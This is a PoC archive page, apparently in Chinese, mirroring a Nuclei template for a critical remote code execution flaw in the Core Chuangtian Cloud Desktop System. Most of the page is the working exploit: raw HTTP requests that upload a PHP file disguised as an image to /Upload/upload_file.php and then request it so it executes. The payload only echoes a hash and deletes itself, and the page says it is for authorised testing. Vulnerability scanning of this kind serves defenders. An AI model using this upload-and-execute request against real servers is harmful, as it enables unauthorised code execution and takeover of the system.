---
title: 'core-chuangtian-cloud-rce: Core Chuangtian Cloud Desktop System - Remote Code Execution'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Core Chuangtian Cloud Desktop System
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/core-chuangtian-cloud-rce.yaml
biupoc_url: https://poc.biu.life/ti/MltQP76XWIVONsWU8jmutB6VSyafsh6RoJo72cvWJ8dYSJMo70IZk0zEn6luV73WziuRxYJRVwxDg7Mx5RAExbg4_FX2L3vgCsQy3k87Tz8G8wh1vkfBvmX1PdfN-UUx-qc
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/core-chuangtian-cloud-rce.yaml
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/core-chuangtian-cloud-rce.yaml
- https://github.com/Elsfa7-110/kenzer-templates/blob/main/nuclei/vulnscan/critical/core-chuangtian-cloud-rce.yaml
---

# core-chuangtian-cloud-rce: Core Chuangtian Cloud Desktop System - Remote Code Execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/MltQP76XWIVONsWU8jmutB6VSyafsh6RoJo72cvWJ8dYSJMo70IZk0zEn6luV73WziuRxYJRVwxDg7Mx5RAExbg4_FX2L3vgCsQy3k87Tz8G8wh1vkfBvmX1PdfN-UUx-qc) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Core Chuangtian Cloud Desktop System
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Core Chuangtian Cloud Desktop System is susceptible to remote code execution vulnerabilities.

## PoC

```yaml
id: core-chuangtian-cloud-rce

info:
  name: Core Chuangtian Cloud Desktop System - Remote Code Execution
  author: pikpikcu
  severity: critical
  description: Core Chuangtian Cloud Desktop System is susceptible to remote code execution vulnerabilities.
  reference:
    - https://mp.weixin.qq.com/s/wH5luLISE_G381W2ssv93g
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H
    cvss-score: 10
    cwe-id: CWE-77,CWE-434
  metadata:
    max-request: 2
  tags: rce,fileupload,intrusive,cloud,chuangtian,vuln
variables:
  string: "core-chuangtian-cloud-rce"

http:
  - raw:
      - |
        POST /Upload/upload_file.php?l=test HTTP/1.1
        Host: {{Hostname}}
        Accept: image/avif,image/webp,image/apng,image/*,*/*;q=0.8
        Accept-Encoding: gzip, deflate
        Cookie: think_language=zh-cn; PHPSESSID_NAMED=h9j8utbmv82cb1dcdlav1cgdf6
        Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryfcKRltGv

        ------WebKitFormBoundaryfcKRltGv
        Content-Disposition: form-data; name="file"; filename="{{randstr}}.php"
        Content-Type: image/avif

        <?php echo md5("{{string}}");unlink(__FILE__);?>
        ------WebKitFormBoundaryfcKRltGv--
      - |
        GET /Upload/test/{{randstr}}.php HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: word
        part: body_2
        words:
          - '{{md5(string)}}'
# digest: 4b0a00483046022100872c49d61adfd9f1ebf24347715981e64246ca687bffebbb6e35e2b115edb87e022100bc271e23c6a5b3e32f91f4d002d4d450948efcf34531725a281597ec7eeb55ab:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_core-chuangtian-cloud-rce-core-chuangtian-cloud-desktop-system-remote-code-execution.yaml`](../../pocs/2025/2025_core-chuangtian-cloud-rce-core-chuangtian-cloud-desktop-system-remote-code-execution.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/core-chuangtian-cloud-rce.yaml
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/core-chuangtian-cloud-rce.yaml
- https://github.com/Elsfa7-110/kenzer-templates/blob/main/nuclei/vulnscan/critical/core-chuangtian-cloud-rce.yaml
